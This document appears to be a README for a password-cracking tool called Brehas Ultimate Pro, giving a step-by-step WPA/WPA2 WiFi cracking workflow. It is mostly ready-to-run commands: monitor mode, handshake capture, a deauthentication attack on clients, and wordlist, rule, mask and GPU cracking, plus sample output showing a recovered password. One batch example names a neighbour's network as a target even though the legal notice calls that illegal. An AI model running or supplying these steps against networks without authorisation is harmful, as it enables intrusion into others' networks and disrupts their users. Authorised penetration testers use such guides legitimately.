# WiFi WPA/WPA2 Cracking Guide

## Overview

Brehas Ultimate Pro v5.2.0 now supports cracking WPA/WPA2 WiFi passwords from capture files!

## Supported Formats

- ✅ `.cap` - Standard pcap capture files
- ✅ `.pcap` - Packet capture files  
- ✅ `.hccapx` - Hashcat format (recommended)
- ✅ `.hccap` - Older hashcat format

## Quick Start

### Step 1: Capture Handshake

First, capture a WPA/WPA2 handshake using tools like `aircrack-ng`:
```bash
# Put wireless card in monitor mode
sudo airmon-ng start wlan0

# Capture handshake
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w capture wlan0mon

# Wait for handshake (deauth client if needed)
sudo aireplay-ng -0 1 -a AA:BB:CC:DD:EE:FF wlan0mon
```

### Step 2: Crack the Password
```bash
# Basic wordlist attack
python brehas.py -f capture-01.cap -w rockyou.txt

# With rules (mutations)
python brehas.py -f handshake.cap -w wifi-passwords.txt --rules best64

# Mask attack (8-10 character passwords)
python brehas.py -f capture.cap -m ?l?l?l?l?d?d?d?d --min 8 --max 10

# Hybrid attack (names + numbers)
python brehas.py -f wifi.cap -w names.txt --hybrid-suffix ?d?d?d?d

# With GPU acceleration
python brehas.py -f capture.cap -w rockyou.txt --gpu

# Long session with resume
python brehas.py -f capture.cap -w huge.txt --session wifi1
# Resume later: python brehas.py --restore wifi1
```

## Output Example
```
============================================================
  BREHAS ULTIMATE PRO v5.2.0 - WIFI EDITION
  Targets: 1 (file mode)
  Mode: CPU (8 threads)
============================================================
[*] Processing: handshake.cap (type: wpa)
[+] WiFi Network: HomeNetwork5G
[+] Loaded WPA/WPA2 handshake from handshake.cap

[████████████████████████████] 100% | 245.8 KH/s | ETA: 0s

============================================================
[+] CRACKED 1/1 TARGETS!

WiFi [HomeNetwork5G]: handshake.cap : MySecurePass123

[+] Saved to: wifi_results.txt
[*] Time: 42.35s
[*] Tested: 10,456,892
============================================================
```

## Converting Capture Formats

### To hccapx (Recommended - Faster)
```bash
# Using cap2hccapx
cap2hccapx capture.cap output.hccapx

# Using hcxpcaptool  
hcxpcaptool -o output.hccapx capture.cap
```

### Verify Handshake
```bash
# Check if handshake is valid
aircrack-ng -w /dev/null capture.cap

# Should show: "1 handshake"
```

## Performance Tips

### WiFi Password Characteristics

WPA/WPA2 passwords must be:
- **8-63 characters** long
- Any printable ASCII characters

Common patterns:
- 8-10 lowercase + digits (most common)
- Words + years (CompanyName2024)
- Names + numbers (John1234)

### Optimized Attacks
```bash
# Start with common WiFi passwords (fastest)
python brehas.py -f capture.cap -w wifi-common.txt

# Then try with rules
python brehas.py -f capture.cap -w rockyou.txt --rules best64

# Targeted mask (8 chars: 6 lower + 2 digits)
python brehas.py -f capture.cap -m ?l?l?l?l?l?l?d?d

# If you know the pattern (e.g., "WiFi" + 8 digits)
python brehas.py -f capture.cap -m WiFi?d?d?d?d?d?d?d?d
```

### Speed Comparison

| Hardware | WPA/WPA2 Speed |
|----------|----------------|
| CPU (8 cores) | ~1,000 PMK/s |
| GPU (RTX 3080) | ~50,000 PMK/s |
| GPU (RTX 4090) | ~100,000 PMK/s |

**Note:** WPA/WPA2 cracking is SLOW because PBKDF2 requires 4,096 iterations!

## Wordlists for WiFi

Recommended wordlists:
- `rockyou.txt` - General passwords
- `probable-v2-wpa-top4800.txt` - WiFi-specific
- `weakpass.com` collections - High-quality lists
- Custom lists with company names, locations

## Multiple Captures
```bash
# Create file list
cat > captures.txt << EOF
home_wifi.cap
office_wifi.cap
neighbor_wifi.cap
EOF

# Crack all
python brehas.py --files captures.txt -w rockyou.txt --gpu
```

## Legal Notice

⚠️ **CRITICAL LEGAL WARNING**

WiFi cracking is **ILLEGAL** unless you have:
1. **Written permission** from the network owner
2. **Your own network** for testing
3. **Authorized penetration test** contract

**Authorized uses ONLY:**
- ✅ Your own WiFi network
- ✅ Client's network (with contract)
- ✅ Lab/test environments
- ✅ Educational setups

**ILLEGAL uses:**
- ❌ Neighbor's WiFi
- ❌ Coffee shop WiFi
- ❌ Any network without permission
- ❌ Unauthorized access

**Penalties can include:**
- Heavy fines
- Criminal charges
- Prison time
- Civil lawsuits

## Troubleshooting

### Error: "Could not parse WiFi capture"

**Solutions:**
```bash
# Verify handshake exists
aircrack-ng capture.cap

# Convert to hccapx
cap2hccapx capture.cap output.hccapx

# Try with hccapx file
python brehas.py -f output.hccapx -w rockyou.txt
```

### Error: "No valid targets loaded"

The capture file may not contain a complete handshake. Recapture with:
```bash
sudo airodump-ng -c CHANNEL --bssid MAC -w newcapture wlan0mon
```

### Slow Performance

WPA/WPA2 is intentionally slow (PBKDF2). Solutions:
- ✅ Use GPU acceleration (`--gpu`)
- ✅ Use targeted wordlists
- ✅ Use mask attacks for known patterns
- ✅ Start with common passwords first

## Best Practices

1. **Always capture clean handshakes**
   - Verify with `aircrack-ng`
   - Recapture if uncertain

2. **Use appropriate wordlists**
   - Start small (top 10K passwords)
   - Scale up if needed
   - Use targeted lists for specific scenarios

3. **Save sessions for long cracks**
```bash
   python brehas.py -f wifi.cap -w huge.txt --session wifi1
```

4. **Combine attack methods**
```bash
   # 1. Common passwords
   python brehas.py -f wifi.cap -w common.txt
   
   # 2. Rockyou + rules
   python brehas.py -f wifi.cap -w rockyou.txt --rules best64
   
   # 3. Targeted masks
   python brehas.py -f wifi.cap -m ?l?l?l?l?l?l?d?d
```

## Advanced Techniques

### Distributed Cracking (Future)

Coming in v6.0:
```bash
# Server
python brehas.py -f wifi.cap --distributed-server 9999

# Clients (multiple machines)
python brehas.py --distributed-client server_ip:9999
```

### Rainbow Tables (Future)

Pre-computed PMK tables for common SSIDs (planned feature).

## Resources

- [Aircrack-ng Suite](https://www.aircrack-ng.org/)
- [Hashcat WiFi Guide](https://hashcat.net/wiki/doku.php?id=cracking_wpawpa2)
- [WiFi Pentesting Tools](https://github.com/topics/wifi-hacking)
- [WPA/WPA2 Security](https://en.wikipedia.org/wiki/Wi-Fi_Protected_Access)
